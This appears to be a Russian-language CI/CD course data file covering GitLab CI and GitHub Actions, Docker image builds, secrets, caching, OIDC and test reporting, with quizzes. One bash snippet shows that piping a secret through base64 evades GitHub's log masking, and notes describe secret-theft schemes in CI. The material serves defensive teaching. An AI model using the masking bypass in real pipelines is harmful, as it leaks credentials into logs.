                  caption: 'rules, матрица и защита деплоя',
                  lang: 'yaml',
                  code: 'default:\n  interruptible: true\n  retry:\n    max: 2\n    when: [runner_system_failure, stuck_or_timeout_failure]\n\nlint:\n  stage: lint\n  image: python:3.12-slim\n  script: [pip install ruff, ruff check .]\n  rules:\n    - if: $CI_PIPELINE_SOURCE == "merge_request_event"\n    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH\n\nunit:\n  stage: test\n  image: python:3.12-slim\n  parallel:\n    matrix:\n      - PY: ["3.11", "3.12"]\n  script:\n    - pip install -r requirements.txt\n    - pytest -q --junitxml=report.xml\n  artifacts:\n    when: always\n    reports:\n      junit: report.xml\n    expire_in: 1 week\n\ndeploy:prod:\n  stage: deploy\n  resource_group: production\n  interruptible: false\n  script: [./deploy.sh]\n  rules:\n    - if: $CI_COMMIT_TAG =~ /^v\\d+\\.\\d+\\.\\d+$/\n      when: manual\n',
                },
                {
                  type: 'note',
                  text: 'rules проверяются сверху вниз, и первое совпадение определяет судьбу job-а — поэтому общее правило без when: manual должно идти после частного. changes: работает только для push и merge request и смотрит на diff относительно target-ветки, exists: — на файлы в репозитории. Отлаживать конфиг удобно через CI Lint (он показывает итоговый YAML после include и extends) и локальный прогон gitlab-ci-local.',
                },
              ],
            },
            {
              id: 'cd-l3-s2',
              title: 'GitHub Actions vs GitLab CI',
              type: 'theory',
              blocks: [
                {
                  type: 'table',
                  caption: 'Сравнение',
                  head: ['Аспект', 'GitHub Actions', 'GitLab CI'],
                  rows: [
                    ['Файл', '.github/workflows/*.yml', '.gitlab-ci.yml (один)'],
                    ['Единица', 'workflow → jobs → steps', 'stages → jobs → script'],
                    ['Параллелизм', 'jobs по умолчанию параллельны', 'внутри stage — параллельно'],
                    ['Зависимости', 'needs: [job1]', 'needs: [job] (ускоряет), иначе по stages'],
                    ['Секреты', 'Settings → Secrets → ${{ secrets.X }}', 'Settings → CI/CD → $VAR'],
                    ['Кэш', 'actions/cache@v4', 'cache:'],
                    ['Артефакты', 'actions/upload-artifact@v4', 'artifacts:'],
                    ['Docker', 'просто docker build', 'services: docker:dind'],
                  ],
                },
                { type: 'note', text: 'GitHub Actions — стандарт в Open Source (бесплатно для публичных репозиториев). GitLab CI — часто в enterprise (self-hosted, интеграция с GitLab). Синтаксис разный, идеи одинаковые.' },
                {
                  type: 'table',
                  caption: 'Сравнение за пределами базового синтаксиса',
                  head: ['Аспект', 'GitHub Actions', 'GitLab CI', 'Jenkins'],
                  rows: [
                    ['Runner-ы', 'hosted ubuntu/windows/macos + self-hosted', 'shared runners + свои', 'только свои агенты'],
                    ['Матрица', 'strategy.matrix, include/exclude', 'parallel:matrix', 'matrix в declarative'],
                    ['Переиспользование', 'composite action, reusable workflow', 'include, extends, !reference', 'shared libraries'],
                    ['Аппрувы', 'environments + required reviewers', 'protected environments', 'input step, ручной stage'],
                    ['OIDC в облако', 'permissions: id-token', 'id_tokens', 'через плагин'],
                    ['Локальный прогон', 'act', 'gitlab-ci-local', 'jenkinsfile-runner'],
                    ['Отмена старых прогонов', 'concurrency.cancel-in-progress', 'interruptible + auto-cancel', 'abortPrevious'],
                  ],
                },
                {
                  type: 'mermaid',
                  caption: 'Одни и те же понятия, разные имена',
                  code: 'graph LR\n  WF["workflow (.github/workflows)"] --> PL["pipeline (.gitlab-ci.yml)"]\n  J["job"] --> GJ["job внутри stage"]\n  S["step: uses / run"] --> SC["script + before_script"]\n  A["action"] --> INC["include / extends"]\n  M["strategy.matrix"] --> PM["parallel:matrix"]\n  E["environment"] --> GE["environment + approval"]\n  C["actions/cache"] --> GC["cache:"]\n  AR["upload-artifact"] --> GA["artifacts:"]',
                },
                {
                  type: 'p',
                  text: 'Выбор инструмента редко бывает техническим. GitHub Actions выигрывает там, где код уже в GitHub: нулевая настройка, бесплатные минуты для публичных репозиториев, огромный Marketplace. GitLab CI силён в self-hosted enterprise: один продукт на репозиторий, registry, безопасность и деплой, а runner-ы живут в вашем контуре. Jenkins остаётся у тех, кому нужны десятки legacy-плагинов, произвольный Groovy или строгие требования к размещению — ценой администрирования и хрупкости.',
                },
                {
                  type: 'note',
                  text: 'Миграция «один к одному» почти всегда плохая идея: в GitLab стадия задаёт порядок, в GitHub порядок задаёт needs, а matrix, environments и кэш устроены по-разному. Сначала выпишите проверки и артефакты пайплайна, потом переносите их как независимые job-ы с явными needs — так вы получите DAG, а не копию чужой структуры.',
                },
              ],
            },
            {
              id: 'cd-l3-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте концепцию GitHub Actions и аналог в GitLab CI',
                pairs: [
                  { left: 'workflow (.github/workflows/*.yml)', right: '.gitlab-ci.yml' },
                  { left: 'job', right: 'job внутри stage' },
                  { left: '${{ secrets.X }}', right: '$X (из CI/CD Settings)' },
                  { left: 'actions/cache@v4', right: 'cache:' },
                ],
                explanation: 'Идеи одинаковые, синтаксис разный. Зная одно, второе — вопрос привычки.',
              },
            },
            {
              id: 'cd-l3-s4',
              title: 'Docker-in-Docker (dind)',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'В GitLab CI, чтобы собрать Docker-образ, нужен Docker. По умолчанию в job-е его нет. Решение — services: docker:24-dind (Docker-in-Docker): рядом с job-ом поднимается контейнер с Docker daemon, job к нему подключается.' },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'Docker build в GitLab CI',
                  code: 'build:\n  stage: build\n  image: docker:24\n  services:\n    - name: docker:24-dind\n      alias: docker\n  variables:\n    DOCKER_HOST: tcp://docker:2376\n    DOCKER_TLS_CERTDIR: "/certs"\n  before_script:\n    - echo "$CI_REGISTRY_PASSWORD" | docker login -u "$CI_REGISTRY_USER" --password-stdin $CI_REGISTRY\n  script:\n    - docker build -t $CI_REGISTRY_IMAGE:$CI_COMMIT_SHA .\n    - docker push $CI_REGISTRY_IMAGE:$CI_COMMIT_SHA',
                },
                {
                  type: 'list',
                  items: [
                    'services: docker:24-dind — рядом поднимается Docker daemon',
                    'DOCKER_HOST: tcp://docker:2376 — как к нему подключиться',
                    'DOCKER_TLS_CERTDIR — TLS-сертификаты (по умолчанию в /certs)',
                    'Альтернатива dind — Kaniko, Buildah (rootless, без Docker daemon)',
                    'Kaniko безопаснее: нет привилегированного контейнера, работает без dind',
                  ],
                },
                { type: 'note', text: 'Docker-in-Docker — стандарт в GitLab CI, но требует привилегированного контейнера (privileged: true) — риск безопасности. В 2025 всё чаще используют Kaniko: собирает Docker-образ без Docker daemon, работает rootless. Для Kubernetes — BuildKit в rootless-режиме. На собеседовании senior DevOps спросят «как собираете Docker в CI?» — «Kaniko или BuildKit rootless».' },
                {
                  type: 'p',
                  text: 'Job в GitLab CI — это контейнер, созданный из image. Клиента docker в нём может не быть, а главное — нет daemon: сборка образа требует доступа к Docker API, а не просто бинарника. Отсюда три семейства решений: sidecar-контейнер с daemon (dind), проброс сокета хоста (socket binding) и rootless-сборщики без daemon (Kaniko, Buildah, BuildKit). Выбор влияет на безопасность и на то, будет ли кэш слоёв переживать запуск. При dind контейнер docker:24-dind поднимается рядом, а job общается с ним по сети. По умолчанию включён TLS: сертификаты генерируются в /certs, порт 2376, поэтому DOCKER_HOST: tcp://docker:2376 и DOCKER_TLS_CERTDIR: "/certs". Отключение TLS (DOCKER_TLS_CERTDIR: "") переводит daemon на 2375 без шифрования — допустимо только внутри изолированной сети и на одноразовом runner-е, иначе это открытый Docker API для всей подсети.',
                },
                {
                  type: 'table',
                  caption: 'Способы собрать образ в CI',
                  head: ['Способ', 'privileged', 'Daemon', 'Кэш слоёв', 'Безопасность'],
                  rows: [
                    ['dind (sidecar)', 'да', 'свой, в контейнере', 'registry или inline', 'низкая: daemon под root'],
                    ['socket binding', 'нет, но сокет = root', 'хостовый', 'хостовый, между job-ами', 'низкая: доступ к хосту'],
                    ['Kaniko', 'нет', 'нет', 'registry (--cache-repo)', 'высокая'],
                    ['Buildah', 'нет, rootless', 'нет', 'local или registry', 'высокая'],
                    ['BuildKit rootless', 'нет', 'rootless-сборщик', 'registry, local', 'высокая, быстрее Kaniko'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Kaniko вместо dind: без daemon и без privileged',
                  lang: 'yaml',
                  code: 'build:\n  stage: build\n  image:\n    name: gcr.io/kaniko-project/executor:v1.23.2-debug\n    entrypoint: [""]      # иначе entrypoint съест script\n  variables:\n    DOCKER_CONFIG: /kaniko/.docker\n  before_script:\n    - mkdir -p /kaniko/.docker\n    - echo "{\\"auths\\":{\\"$CI_REGISTRY\\":{\\"username\\":\\"$CI_REGISTRY_USER\\",\\"password\\":\\"$CI_REGISTRY_PASSWORD\\"}}}" > /kaniko/.docker/config.json\n  script:\n    - /kaniko/executor\n      --context "$CI_PROJECT_DIR"\n      --dockerfile Dockerfile\n      --destination "$CI_REGISTRY_IMAGE:$CI_COMMIT_SHA"\n      --cache=true\n      --cache-repo "$CI_REGISTRY_IMAGE/cache"\n',
                },
                {
                  type: 'note',
                  text: 'Практика: dind удобен, но требует privileged, а значит контейнер job-а получает почти хостовые права — Dockerfile из PR становится вектором атаки. Поэтому сборку из недоверенных веток выносят в Kaniko или rootless BuildKit, а dind оставляют доверенным main-сборкам. Кэш dind-а не переживает job, так что без registry-кэша каждая сборка начинается с нуля.',
                },
              ],
            },
            {
              id: 'cd-l3-s5',
              title: 'Проверь себя: dind',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Зачем нужен services: docker:24-dind в GitLab CI?',
                options: [
                  { id: 'a', text: 'Ускоряет сборку' },
                  { id: 'b', text: 'Запускает Docker daemon рядом с job-ом — чтобы можно было делать docker build' },
                  { id: 'c', text: 'Заменяет docker registry' },
                  { id: 'd', text: 'Требуется для GitLab' },
                ],
                correct: ['b'],
                explanation:
                  'В GitLab CI job работает в контейнере без Docker daemon. services: docker:24-dind поднимает daemon рядом (sidecar), и job подключается к нему через DOCKER_HOST. Без dind — docker build не работает. Альтернативы: Kaniko, Buildah (rootless, без dind).',
              },
            },
          ],
        },
        {
          id: 'cd-l4',
          title: 'Секреты, кэш, артефакты',
          minutes: 35,
          steps: [
            {
              id: 'cd-l4-s1',
              title: 'Секреты: как не утечь',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Секреты (токены, пароли, API-ключи) не должны быть в коде. CI/CD даёт механизм «переменных окружения», которые подставляются во время выполнения и маскируются в логах.' },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'GitHub Actions',
                  code: '# 1. Settings → Secrets and variables → Actions → New repository secret\n#    Имя: DATABASE_URL, Значение: postgres://...\n\n# 2. Использование в workflow\njobs:\n  deploy:\n    runs-on: ubuntu-latest\n    steps:\n      - name: Deploy\n        env:\n          DATABASE_URL: ${{ secrets.DATABASE_URL }}\n          API_KEY: ${{ secrets.API_KEY }}\n        run: |\n          ./deploy.sh\n# В логах значение будет *** (masked)',
                },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'GitLab CI',
                  code: '# 1. Settings → CI/CD → Variables → Add variable\n#    Ключ: DATABASE_URL, Значение: ..., Masked: ✓, Protected: ✓\n\ndeploy:\n  script:\n    - ./deploy.sh\n  variables:\n    DATABASE_URL: $DATABASE_URL\n\n# Masked — значение скрыто в логах\n# Protected — доступно только в protected branches (main, tags)',
                },
                { type: 'note', text: 'Правила: (1) никогда не echo секрет — маскирование работает, но лучше не проверять; (2) не передавайте секреты в PR из fork — GitHub по умолчанию их не даёт; (3) ротация раз в N месяцев; (4) OIDC вместо долгоживущих ключей.' },
                {
                  type: 'p',
                  text: 'Секрет живёт дольше, чем кажется: его создают один раз, а используют годами. Поэтому важнее не «где лежит токен», а жизненный цикл: область видимости (репозиторий, environment, организация), способ инъекции (только в конкретный шаг, а не в env всего workflow), маскирование в логах и дата ротации. GitHub маскирует точное значение секрета, но производные строки — base64, JSON-экранирование, склейка — уже видны в логе. Отсюда правило: не печатать секрет и не пропускать его через инструменты, которые логируют аргументы.',
                },
                {
                  type: 'table',
                  caption: 'Где что хранить',
                  head: ['Хранилище', 'Область', 'Когда подходит', 'Риск'],
                  rows: [
                    ['Repository secret', 'все workflow репозитория', 'общие токены (registry, chat)', 'любой job может прочитать'],
                    ['Environment secret', 'job с environment', 'прод-ключи и деплой', 'нужен аппрув, но защищает'],
                    ['Organization secret', 'выбранные репозитории', 'единый registry token', 'широкий blast radius'],
                    ['vars', 'все workflow, не маскируется', 'конфиг: URL, регион', 'секрет в vars = утечка'],
                    ['Vault / SSM + OIDC', 'динамические креды', 'прод, БД, облака', 'сложнее настроить'],
                    ['.env в git', 'навсегда в истории', 'никогда', 'ротация всего, что было'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Найти утечку, завести секрет, проверить маскирование',
                  lang: 'bash',
                  code: '# 1. утечка ловится до пуша и в CI\ngitleaks detect --source . --redact -v\n\n# 2. завести секрет, не вставляя его в историю shell\ngh secret set DATABASE_URL --body "$(cat .env.prod)"\ngh secret list\n\n# 3. показать, почему маска не всесильна\necho "$DATABASE_URL" | base64   # это значение GitHub уже не замаскирует',
                },
                {
                  type: 'note',
                  text: 'Самая частая схема кражи: workflow на pull_request_target с секретами делает checkout кода из PR и запускает его — токен уходит атакующему. Второй по частоте — action из Marketplace, закреплённый по плавающему тегу: владелец репозитория может переписать тег и получить ваши секреты. Поэтому actions пинят по commit SHA, GITHUB_TOKEN ограничивают permissions: contents: read, а прод-секреты кладут в environment с обязательным ревью.',
                },
              ],
            },
            {
              id: 'cd-l4-s2',
              title: 'Кэш и артефакты',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'actions/cache — ускорение установки',
                  code: '- uses: actions/cache@v4\n  with:\n    path: |\n      ~/.cache/pip\n      ~/.cache/uv\n    key: ${{ runner.os }}-pip-${{ hashFiles(\'**/requirements*.txt\') }}\n    restore-keys: |\n      ${{ runner.os }}-pip-\n\n# key — уникальный ключ кэша\n# hashFiles — хэш файла; изменился requirements.txt — новый кэш\n# restore-keys — fallback: если точного нет, взять частичное совпадение',
                },
                { type: 'note', text: 'Кэш и артефакты — разные вещи. Кэш — «переиспользовать между запусками» (pip-пакеты, node_modules). Артефакт — «передать из job-а в job / в UI / в релиз» (собранный jar, Docker-образ, отчёт тестов). Не путайте.' },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'Артефакты — передача между job-ами',
                  code: 'jobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - run: pip install build && python -m build\n      - uses: actions/upload-artifact@v4\n        with:\n          name: dist\n          path: dist/\n\n  deploy:\n    needs: build\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/download-artifact@v4\n        with:\n          name: dist\n          path: dist/\n      - run: ./deploy.sh dist/*.whl',
                },
                {
                  type: 'p',
                  text: 'actions/cache ищет точное совпадение по key, а если его нет — берёт самый свежий кэш по префиксу из restore-keys. Кэш неизменяем: записать новое значение под существующим ключом нельзя, поэтому ключ обязан меняться вместе с зависимостями — hashFiles(\'**/uv.lock\') решает это. Область видимости — ветка: кэш основной ветки доступен всем, кэш feature-ветки только ей. Лимит — 10 ГБ на репозиторий, вытеснение по давности (7 дней без обращений), так что кэш — оптимизация, а не хранилище.',
                },
                {
                  type: 'table',
                  caption: 'Кэш, артефакт, образ и образ runner-а',
                  head: ['Механизм', 'Живёт', 'Область', 'Зачем'],
                  rows: [
                    ['Кэш', 'между запусками, до 7 дней без обращений', 'ветка и default', 'пакеты, компиляция, тулчейн'],
                    ['Артефакт', 'после прогона, 1–90 дней', 'workflow run', 'отчёты, бинарь, скриншоты'],
                    ['Образ в registry', 'недели и годы', 'все окружения', 'деплой по digest'],
                    ['Prebuilt runner / AMI', 'пока жив образ', 'пул runner-ов', 'предустановленные зависимости'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Точный ключ, fallback и артефакты с слиянием',
                  lang: 'yaml',
                  code: '- uses: actions/cache@v4\n  id: cache\n  with:\n    path: ~/.cache/uv\n    key: uv-${{ runner.os }}-${{ hashFiles(\'uv.lock\') }}\n    restore-keys: |\n      uv-${{ runner.os }}-\n\n- if: steps.cache.outputs.cache-hit != \'true\'\n  run: uv sync --frozen\n\n- uses: actions/upload-artifact@v4\n  if: always()\n  with:\n    name: reports-${{ matrix.python }}\n    path: reports/\n    retention-days: 14\n    if-no-files-found: warn\n\n- uses: actions/download-artifact@v4\n  with:\n    pattern: reports-*\n    merge-multiple: true\n    path: all-reports\n',
                },
                {
                  type: 'note',
                  text: 'Кэш не должен быть условием успеха: промах обязан давать медленный, но зелёный прогон. Если пайплайн проходит только на прогретом кэше, у вас скрытая зависимость от состояния, и первый же прогон в новом форке это покажет. Ветка PR получает собственное пространство кэша, поэтому отравить кэш основной ветки из форка нельзя — но и сэкономить на чужом кэше не получится.',
                },
              ],
            },
            {
              id: 'cd-l4-s3',
              title: 'Проверь себя: кэш vs артефакт',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Чем артефакт отличается от кэша в CI?',
                options: [
                  { id: 'a', text: 'Ничем' },
                  { id: 'b', text: 'Артефакт — результат сборки, передаётся между job-ами; кэш — ускорение повторных запусков' },
                  { id: 'c', text: 'Кэш — для Docker, артефакт — для тестов' },
                  { id: 'd', text: 'Артефакт — платный' },
                ],
                correct: ['b'],
                explanation: 'Артефакт = «продукт»: собранный jar, Docker-образ, отчёт. Кэш = «ускоритель»: pip-пакеты, node_modules. Артефакт передаётся из job-а в job, кэш переиспользуется между запусками.',
              },
            },
            {
              id: 'cd-l4-s4',
              title: 'OIDC: секреты без секретов',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Классика: положить AWS_ACCESS_KEY_ID в GitHub Secrets. Плохо — ключ живёт годами, утечёт — катастрофа. OIDC (OpenID Connect): GitHub Actions генерирует JWT на время job-а, облако проверяет и выдаёт временные креды на 1 час. Нет ключей — нечего красть.' },
                {
                  type: 'mermaid',
                  caption: 'OIDC: GitHub Actions → AWS',
                  code: 'sequenceDiagram\n    participant Job as GitHub Job\n    participant GH as GitHub<br/>(OIDC issuer)\n    participant AWS as AWS STS\n    participant S3 as S3\n\n    Job->>GH: запрос JWT\n    GH-->>Job: JWT (подписан GitHub, 5 мин)\n    Job->>AWS: AssumeRoleWithWebIdentity(JWT)\n    AWS->>GH: проверка подписи JWT\n    AWS-->>Job: временные креды (1 час)\n    Job->>S3: upload (с временными кредами)',
                },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'GitHub Actions + OIDC → AWS',
                  code: 'permissions:\n  id-token: write   # обязательно для OIDC\n  contents: read\n\nsteps:\n  - uses: aws-actions/configure-aws-credentials@v4\n    with:\n      role-to-assume: arn:aws:iam::123456789:role/GitHubDeploy\n      aws-region: eu-west-1\n    # Никаких AWS_ACCESS_KEY_ID в secrets!',
                },
                { type: 'note', text: 'На собеседовании: «Как безопасно передать AWS-креды в CI?» — правильный ответ «OIDC, без хранения ключей». Плохой — «положить в GitHub Secrets, они же шифрованы». Ключ живёт годами, утечка = катастрофа. OIDC: утёк — истёк через час. Работает для AWS, GCP, Azure, HashiCorp Vault.' },
                {
                  type: 'p',
                  text: 'OIDC-токен GitHub — это подписанный JWT с набором claims. Облако проверяет подпись по публичным ключам GitHub и условия trust policy: кто выдал (iss), для кого предназначен (aud) и, главное, sub — кто именно запрашивает. Именно sub ограничивает доступ: repo:org/app:ref:refs/heads/main пускает только main, repo:org/app:environment:prod — только job с environment prod. Без условия по sub роль сможет принять токен из любого workflow любой организации.',
                },
                {
                  type: 'table',
                  caption: 'Claims, на которых строят trust policy',
                  head: ['Claim', 'Пример', 'Зачем нужен'],
                  rows: [
                    ['iss', 'token.actions.githubusercontent.com', 'отсечь чужих эмитентов'],
                    ['aud', 'sts.amazonaws.com', 'токен выдан именно для этого сервиса'],
                    ['sub (ref)', 'repo:org/app:ref:refs/heads/main', 'только main, не любой PR'],
                    ['sub (env)', 'repo:org/app:environment:prod', 'только после аппрува environment'],
                    ['job_workflow_ref', 'org/app/.github/workflows/deploy.yml@refs/heads/main', 'для reusable workflow'],
                    ['repository, ref, event_name', 'org/app, refs/heads/main, push', 'дополнительные условия'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Рабочий job без единого статического ключа',
                  lang: 'yaml',
                  code: 'permissions:\n  id-token: write        # без этого токена не будет\n  contents: read\n\njobs:\n  deploy:\n    runs-on: ubuntu-latest\n    environment: prod\n    steps:\n      - uses: actions/checkout@v4\n      - uses: aws-actions/configure-aws-credentials@v4\n        with:\n          role-to-assume: arn:aws:iam::123456789012:role/gha-deploy-prod\n          aws-region: eu-west-1\n          role-session-name: gha-${{ github.run_id }}\n      - run: aws s3 sync dist/ s3://app-prod --delete\n',
                },
                {
                  type: 'note',
                  text: 'Типичные ошибки: оставить id-token: write на уровне всего workflow, хотя токен нужен одному job-у; разрешить sub вида repo:org/app:* — тогда деплой в прод доступен из любой ветки и из PR; забыть, что токен выдаётся и для pull_request (sub указывает на refs/pull/...), и не проверить, что trust policy это отсекает. Для GCP и Azure схема та же, меняются только имена полей: workload identity pool и attribute condition или federated credential с subject.',
                },
              ],
            },
            {
              id: 'cd-l4-s5',
              title: 'Проверь себя: OIDC',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Почему OIDC безопаснее долгоживущих ключей в GitHub Secrets?',
                options: [
                  { id: 'a', text: 'OIDC быстрее' },
                  { id: 'b', text: 'OIDC выдаёт временные креды (1 час) — утечка ограничена по времени' },
                  { id: 'c', text: 'GitHub Secrets не шифрует' },
                  { id: 'd', text: 'OIDC не требует интернета' },
                ],
                correct: ['b'],
                explanation:
                  'Долгоживущий ключ утёк — катастрофа на годы. OIDC: JWT на 5 минут → временные креды на 1 час. Утекли — истекут. Плюс в IAM trust policy — только конкретный репозиторий/ветка. Стандарт для CI в 2025. Работает для AWS, GCP, Azure, Vault.',
              },
            },
          ],
        },
      ],
    },

    // ─────────────────────────────────────────────
    // m2 — Тесты, Docker, Jenkins (было cd-m2 + cd-l12 + cd-l18)
    // ─────────────────────────────────────────────
    {
      id: 'cd-b-m2',
      title: 'Тесты, Docker, Jenkins',
      lessons: [
        {
          id: 'cd-l5',
          title: 'Тесты в CI: pytest, Playwright, репорты',
          minutes: 35,
          steps: [
            {
              id: 'cd-l5-s1',
              title: 'pytest в CI',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'Полный CI для Python-проекта',
                  code: 'name: CI\non: [push, pull_request]\n\njobs:\n  test:\n    runs-on: ubuntu-latest\n    strategy:\n      fail-fast: false\n      matrix:\n        python-version: ["3.11", "3.12"]\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-python@v5\n        with:\n          python-version: ${{ matrix.python-version }}\n          cache: "pip"\n      - run: pip install -r requirements-dev.txt\n      - name: Lint\n        run: ruff check .\n      - name: Type check\n        run: mypy src/\n      - name: Tests\n        run: pytest -v --junitxml=report.xml --cov=src --cov-report=xml\n      - uses: actions/upload-artifact@v4\n        if: always()\n        with:\n          name: reports-${{ matrix.python-version }}\n          path: |\n            report.xml\n            coverage.xml',
                },
                {
                  type: 'list',
                  items: [
                    'cache: pip — встроенный кэш setup-python, не нужен actions/cache',
                    '--junitxml — отчёт в формате JUnit (GitHub/GitLab покажут тесты в UI)',
                    '--cov — покрытие, --cov-report=xml — для Codecov/SonarQube',
                    'if: always() на upload-artifact — сохранить отчёты, даже если тесты упали',
                    'fail-fast: false — упала одна версия Python, остальные продолжают',
                  ],
                },
                { type: 'note', text: 'JUnit XML — стандарт отчётов о тестах. Почти все CI-системы его понимают: показывают «5 passed, 2 failed» в PR, с ссылками на упавшие тесты.' },
                {
                  type: 'p',
                  text: 'Для пайплайна существует только код возврата процесса, а для людей — отчёт. Поэтому в CI важны три вещи: тесты падают с ненулевым кодом (а не печатают «FAILED» и выходят с нулём), машиночитаемый отчёт попадает в артефакты, а окружение детерминировано — TZ, локаль, seed, hash seed и версия Python фиксированы. Иначе «падает только в CI» превращается в археологию по логам вместо починки.',
                },
                {
                  type: 'table',
                  caption: 'Флаги pytest, которые нужны в пайплайне',
                  head: ['Флаг', 'Что делает', 'Ловушка'],
                  rows: [
                    ['--junitxml=report.xml', 'отчёт JUnit для UI CI', 'путь должен существовать, отчёт один на весь прогон'],
                    ['-x / --maxfail=N', 'остановиться на первом падении', 'экономит минуты, но скрывает остальные поломки'],
                    ['--timeout=120', 'лимит на тест (pytest-timeout)', 'без него зависший тест съедает весь timeout job-а'],
                    ['-n auto', 'параллелизм через xdist', 'на 2 ядрах выигрыш невелик, а тесты с общим стейтом ломаются'],
                    ['--cov-fail-under=85', 'ворота по покрытию', 'общее покрытие падает от одного нового модуля — считайте diff coverage'],
                    ['-p no:cacheprovider', 'не писать .pytest_cache', 'нужно на read-only файловой системе'],
                    ['--durations=10', 'топ медленных тестов', 'дешевле любого профайлера для ускорения CI'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Код возврата 5 — это провал, а не успех',
                  lang: 'bash',
                  code: 'set -uo pipefail\nexport TZ=UTC PYTHONHASHSEED=0 PYTHONDONTWRITEBYTECODE=1\n\npython -m pytest -q -rf \\\n  --maxfail=1 --timeout=120 --durations=10 \\\n  --cov=src --cov-fail-under=85 --cov-report=xml \\\n  --junitxml=reports/junit.xml -n auto\nrc=$?\nif [ "$rc" -eq 5 ]; then\n  echo "Ни один тест не собран — это провал пайплайна"; exit 1\nfi\nexit "$rc"   # 0 — ок, 1 — падения, 2 — прервано, 3 — внутренняя ошибка',
                },
                {
                  type: 'note',
                  text: 'pytest возвращает 5, когда не собрал ни одного теста. Это классическая зелёная сборка без проверок: переименовали каталог, сломали testpaths — и CI «прошёл». Второй антипаттерн — pytest ... || true, который маскирует любое падение. Если нужен «мягкий» прогон (например, экспериментальные тесты), используйте continue-on-error на уровне job-а: статус останется видимым, а workflow не сломается.',
                },
              ],
            },
            {
              id: 'cd-l5-s2',
              title: 'Playwright в CI',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'E2E-тесты с Playwright',
                  code: 'jobs:\n  e2e:\n    runs-on: ubuntu-latest\n    timeout-minutes: 20\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-python@v5\n        with: { python-version: "3.12" }\n      - run: pip install -r requirements-dev.txt\n      - name: Install Playwright browsers\n        run: playwright install --with-deps chromium\n      - name: Run E2E tests\n        env:\n          BASE_URL: ${{ secrets.STAGING_URL }}\n        run: pytest tests/e2e/ -n 4 --tracing=retain-on-failure\n      - name: Upload traces\n        if: failure()\n        uses: actions/upload-artifact@v4\n        with:\n          name: playwright-traces\n          path: test-results/\n          retention-days: 7',
                },
                {
                  type: 'list',
                  items: [
                    'playwright install --with-deps — установить браузеры + системные зависимости',
                    '-n 4 — pytest-xdist, 4 параллельных теста',
                    '--tracing=retain-on-failure — trace сохранится только для упавших',
                    'if: failure() на upload — не тратить место, если тесты прошли',
                    'timeout-minutes — общий таймаут job-а (защита от «зависших» тестов)',
                  ],
                },
                { type: 'note', text: 'Playwright в CI — отдельная боль. Браузеры ~500 МБ, требуют libnss3, libatk, libgtk и т. д. --with-deps ставит их через apt.' },
                {
                  type: 'p',
                  text: 'Playwright запускает настоящий Chromium, Firefox или WebKit, а не эмулятор DOM. Отсюда две статьи расходов: скачивание браузеров (сотни мегабайт) и системные библиотеки (libnss3, libatk, libgbm). Флаг --with-deps ставит и то и другое через apt, поэтому требует root и добавляет минуту-две. Версия браузера должна совпадать с версией пакета, иначе тесты ведут себя иначе, чем локально, — в CI фиксируйте версию Playwright в lock-файле.',
                },
                {
                  type: 'table',
                  caption: 'Как ставить браузеры в CI',
                  head: ['Способ', 'Время', 'Кэш', 'Когда выбирать'],
                  rows: [
                    ['install --with-deps', '1–2 минуты', '~/.cache/ms-playwright', 'дефолт для GitHub-hosted'],
                    ['Docker-образ Playwright', '0', 'не нужен', 'когда важна точная версия браузеров'],
                    ['Кэш браузеров + install', '10–20 секунд', 'да', 'частые прогоны в одном репозитории'],
                    ['Свой образ runner-а', '0', 'не нужен', 'self-hosted, много проектов'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Шардирование, blob-отчёт и склейка',
                  lang: 'yaml',
                  code: 'jobs:\n  e2e:\n    runs-on: ubuntu-latest\n    timeout-minutes: 25\n    strategy:\n      fail-fast: false\n      matrix:\n        shard: [1, 2, 3]\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-node@v4\n        with: { node-version: 20, cache: npm }\n      - run: npm ci\n      - run: npx playwright install --with-deps chromium\n      - run: npx playwright test --shard=${{ matrix.shard }}/3 --reporter=blob\n      - uses: actions/upload-artifact@v4\n        if: always()\n        with:\n          name: blob-${{ matrix.shard }}\n          path: blob-report/\n          retention-days: 7\n\n  merge:\n    needs: e2e\n    if: always()\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/download-artifact@v4\n        with: { pattern: blob-*, path: blob-report, merge-multiple: true }\n      - run: npx playwright merge-reports --reporter=html blob-report\n',
                },
                {
                  type: 'note',
                  text: 'Ретраи задавайте в playwright.config (retries: process.env.CI ? 2 : 0), а не обёрткой вокруг команды: только тогда вы получите метку flaky в отчёте и сможете отличить нестабильный тест от сломанного. workers на двухъядерном runner-е ставьте 2, а не 8 — иначе рост CPU делает таймауты похожими на баги продукта. И никаких sleep: waitFor и expect с автоповтором дают стабильность бесплатно.',
                },
              ],
            },
            {
              id: 'cd-l5-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Зачем в pytest добавлять флаг `--junitxml=report.xml` в CI?',
                options: [
                  { id: 'a', text: 'Ускоряет тесты' },
